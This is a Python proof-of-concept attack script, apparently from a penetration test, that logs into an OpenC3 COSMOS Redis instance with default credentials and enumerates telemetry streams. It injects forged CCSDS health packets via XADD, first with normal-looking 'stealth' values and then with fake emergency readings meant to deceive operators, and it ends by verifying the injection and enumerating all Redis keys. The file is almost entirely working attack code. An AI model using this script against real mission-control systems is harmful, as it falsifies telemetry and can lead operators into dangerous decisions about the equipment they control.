#!/usr/bin/env python3
"""
POC-04: Telemetry Stream Forgery via Redis XADD
POC-04: 透過 Redis XADD 偽造遙測資料流

Target: OpenC3 COSMOS Redis Ephemeral (port 6380)
MITRE ATT&CK: T1565.002 (Transmitted Data Manipulation)

Proves that authenticated Redis user can inject forged CCSDS telemetry
packets into OpenC3 telemetry streams via XADD.

證明已認證的 Redis 使用者可透過 XADD 注入偽造的 CCSDS 遙測封包。
"""

import redis
import struct
import json
import time
import argparse
import os
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def build_ccsds_tlm(apid, data_payload, seq_count=1):
    """
    Build a CCSDS telemetry packet
    建構 CCSDS 遙測封包
    """
    # Primary header: Version(0) | Type(0=tlm) | SecHdr(1) | APID
    word1 = (0 << 13) | (0 << 12) | (1 << 11) | (apid & 0x7FF)
    word2 = (3 << 14) | (seq_count & 0x3FFF)

    # Secondary header: 6 bytes (4 bytes timestamp + 2 bytes subseconds)
    timestamp = int(time.time()) & 0xFFFFFFFF
    sec_header = struct.pack(">IH", timestamp, 0)

    data_length = len(sec_header) + len(data_payload) - 1
    primary = struct.pack(">HHH", word1, word2, data_length)

    return primary + sec_header + data_payload

def main():
    parser = argparse.ArgumentParser(description="POC-04: Telemetry Stream Forgery")
    parser.add_argument("--redis-host", default="localhost")
    parser.add_argument("--redis-port", type=int, default=6380, help="Redis ephemeral port (default 6380)")
    parser.add_argument("--redis-password", default="openc3password")
    parser.add_argument("--redis-user", default="openc3", help="Redis username (requires allkeys+@write for XADD)")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-04",
        "poc_name": "Telemetry Stream Forgery via Redis XADD",
        "mitre_attack": "T1565.002",
        "target": "{}:{}".format(args.redis_host, args.redis_port),
        "timestamp": datetime.now().isoformat(),
        "steps": [],
        "success": False,
        "injected_packets": [],
    }

    create_output_dir(args.output_dir)

    log("=" * 60, evidence_log)
    log("POC-04: 遙測資料流偽造 / Telemetry Stream Forgery", evidence_log)
    log("=" * 60, evidence_log)

    # Step 1: Connect to Redis ephemeral
    log("\n[STEP 1] 連線到 Redis Ephemeral...", evidence_log)
    try:
        r = redis.Redis(host=args.redis_host, port=args.redis_port,
                       username=args.redis_user, password=args.redis_password, decode_responses=False,
                       socket_timeout=5)
        r.ping()
        log("[SUCCESS] Connected to Redis Ephemeral port {}".format(args.redis_port), evidence_log)
        evidence["steps"].append({"step": 1, "action": "Connect", "result": "SUCCESS"})
    except Exception as e:
        log("[FAIL] {}".format(e), evidence_log)
        evidence["steps"].append({"step": 1, "result": "FAIL", "error": str(e)})
        # Try persistent Redis as fallback
        log("[INFO] Trying persistent Redis on port 6379...", evidence_log)
        try:
            r = redis.Redis(host=args.redis_host, port=6379,
                           username=args.redis_user, password=args.redis_password, decode_responses=False,
                           socket_timeout=5)
            r.ping()
            log("[SUCCESS] Connected to Redis Persistent port 6379", evidence_log)
        except Exception as e2:
            log("[FAIL] {}".format(e2), evidence_log)
            evidence["log"] = evidence_log
            save_evidence(evidence, args.output_dir)
            return

    # Step 2: Enumerate telemetry streams
    log("\n[STEP 2] 列舉遙測資料流 / Enumerating telemetry streams...", evidence_log)
    tlm_streams = []
    try:
        # Scan for OpenC3 telemetry stream keys
        for key in r.scan_iter(match=b"*openc3*tlm*", count=100):
            key_type = r.type(key)
            tlm_streams.append({"key": key.decode(errors="replace"), "type": key_type.decode(errors="replace")})
            if len(tlm_streams) >= 30:
                break

        if not tlm_streams:
            # Try broader search
            for key in r.scan_iter(match=b"DEFAULT*", count=100):
                key_type = r.type(key)
                tlm_streams.append({"key": key.decode(errors="replace"), "type": key_type.decode(errors="replace")})
                if len(tlm_streams) >= 30:
                    break

        log("[SUCCESS] Found {} telemetry-related keys:".format(len(tlm_streams)), evidence_log)
        for s in tlm_streams[:15]:
            log("  - {} (type: {})".format(s["key"], s["type"]), evidence_log)
        evidence["steps"].append({
            "step": 2, "action": "Enumerate streams",
            "result": "SUCCESS",
            "streams_found": len(tlm_streams),
            "streams": tlm_streams[:15],
        })
    except Exception as e:
        log("[INFO] Stream enumeration: {}".format(e), evidence_log)

    # Step 3: Inject stealth telemetry (normal-looking values)
    log("\n[STEP 3] 注入隱匿遙測 / Injecting stealth telemetry...", evidence_log)
    target_stream = "DEFAULT__openc3_tlm__INST__HEALTH_STATUS"

    # Build forged CCSDS packet with normal-looking values
    # Simulate: temperature=25.5, voltage=3.3, current=0.5
    normal_data = struct.pack(">fff", 25.5, 3.3, 0.5)
    normal_pkt = build_ccsds_tlm(apid=0x0001, data_payload=normal_data, seq_count=9999)

    try:
        msg_id = r.xadd(
            target_stream.encode(),
            {b"json_data": json.dumps({
                "target_name": "INST",
                "packet_name": "HEALTH_STATUS",
                "time": int(time.time() * 1_000_000_000),  # nanoseconds
                "stored": True,
                "received_count": 99999,
                "buffer": normal_pkt.hex(),
            }).encode()}
        )
        log("[SUCCESS] Stealth packet injected to: {}".format(target_stream), evidence_log)
        log("[SUCCESS] Stream ID: {}".format(msg_id.decode() if isinstance(msg_id, bytes) else msg_id), evidence_log)
        log("[INFO] Forged values: temp=25.5, voltage=3.3, current=0.5", evidence_log)
        evidence["injected_packets"].append({
            "type": "stealth",
            "stream": target_stream,
            "msg_id": msg_id.decode() if isinstance(msg_id, bytes) else str(msg_id),
            "values": {"temperature": 25.5, "voltage": 3.3, "current": 0.5},
        })
        evidence["steps"].append({"step": 3, "action": "Inject stealth telemetry", "result": "SUCCESS"})
    except Exception as e:
        log("[INFO] Injection to {}: {}".format(target_stream, e), evidence_log)
        # Try a simpler stream name
        try:
            simple_stream = "poc04_test_stream"
            msg_id = r.xadd(
                simple_stream.encode(),
                {b"json_data": json.dumps({"forged": True, "poc": "04"}).encode()}
            )
            log("[SUCCESS] Test injection to '{}': {}".format(simple_stream, msg_id), evidence_log)
            evidence["steps"].append({"step": 3, "result": "SUCCESS (test stream)"})
            r.delete(simple_stream.encode())
        except Exception as e2:
            log("[FAIL] {}".format(e2), evidence_log)

    # Step 4: Inject deception telemetry (emergency values)
    log("\n[STEP 4] 注入欺騙遙測（緊急值）/ Injecting deception telemetry...", evidence_log)

    # Build forged packet with emergency values
    emergency_data = struct.pack(">fff", 95.0, 1.1, 5.0)  # Extreme values
    emergency_pkt = build_ccsds_tlm(apid=0x0001, data_payload=emergency_data, seq_count=10000)

    try:
        msg_id = r.xadd(
            target_stream.encode(),
            {b"json_data": json.dumps({
                "target_name": "INST",
                "packet_name": "HEALTH_STATUS",
                "time": int(time.time() * 1_000_000_000),
                "stored": True,
                "received_count": 100000,
                "buffer": emergency_pkt.hex(),
            }).encode()}
        )
        log("[SUCCESS] Emergency packet injected!", evidence_log)
        log("[CRITICAL] 偽造緊急值: temp=95.0, voltage=1.1, current=5.0", evidence_log)
        log("[CRITICAL] 操作員可能因此做出錯誤決策！", evidence_log)
        evidence["injected_packets"].append({
            "type": "deception",
            "stream": target_stream,
            "msg_id": msg_id.decode() if isinstance(msg_id, bytes) else str(msg_id),
            "values": {"temperature": 95.0, "voltage": 1.1, "current": 5.0},
        })
        evidence["steps"].append({"step": 4, "action": "Inject deception telemetry", "result": "SUCCESS"})
        evidence["success"] = True
    except Exception as e:
        log("[INFO] Emergency injection: {}".format(e), evidence_log)

    # Step 5: Verify injection by reading stream
    log("\n[STEP 5] 驗證注入結果 / Verifying injection...", evidence_log)
    try:
        # Read last 5 entries from the stream
        entries = r.xrevrange(target_stream.encode(), count=5)
        if entries:
            log("[SUCCESS] Stream '{}' has entries:".format(target_stream), evidence_log)
            for entry_id, fields in entries:
                eid = entry_id.decode() if isinstance(entry_id, bytes) else str(entry_id)
                log("  - ID: {}".format(eid), evidence_log)
                for k, v in fields.items():
                    kk = k.decode() if isinstance(k, bytes) else str(k)
                    vv = v.decode(errors="replace")[:200] if isinstance(v, bytes) else str(v)[:200]
                    log("    {}: {}".format(kk, vv), evidence_log)
            evidence["steps"].append({
                "step": 5, "action": "Verify injection",
                "result": "SUCCESS",
                "entries_found": len(entries),
            })
        else:
            log("[INFO] No entries found in stream", evidence_log)
    except Exception as e:
        log("[INFO] Verification: {}".format(e), evidence_log)

    # Step 6: Enumerate all accessible Redis data
    log("\n[STEP 6] 列舉可存取的 Redis 資料 / Enumerating Redis data...", evidence_log)
    try:
        db_size = r.dbsize()
        log("[INFO] Total keys in database: {}".format(db_size), evidence_log)

        key_types = {}
        for key in r.scan_iter(count=50):
            ktype = r.type(key).decode() if isinstance(r.type(key), bytes) else str(r.type(key))
            key_types[ktype] = key_types.get(ktype, 0) + 1

        log("[INFO] Key type distribution: {}".format(key_types), evidence_log)
        evidence["steps"].append({
            "step": 6, "action": "Enumerate Redis data",
            "result": "SUCCESS",
            "db_size": db_size,
            "key_types": key_types,
        })
    except Exception as e:
        log("[INFO] Enumeration: {}".format(e), evidence_log)

    r.close()

    # Summary
    log("\n" + "=" * 60, evidence_log)
    if evidence["success"]:
        log("[RESULT] POC-04 成功 / SUCCESS", evidence_log)
        log("[PROOF] 成功注入 {} 個偽造遙測封包".format(len(evidence["injected_packets"])), evidence_log)
        log("[PROOF] {} forged telemetry packets injected".format(len(evidence["injected_packets"])), evidence_log)
    else:
        if evidence["injected_packets"]:
            log("[RESULT] POC-04 部分成功 / PARTIAL SUCCESS", evidence_log)
            evidence["success"] = True
        else:
            log("[RESULT] POC-04 失敗 / FAILED", evidence_log)
    log("=" * 60, evidence_log)

    evidence["log"] = evidence_log
    save_evidence(evidence, args.output_dir)

def save_evidence(evidence, output_dir):
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(output_dir, "poc_04_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False, default=str)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
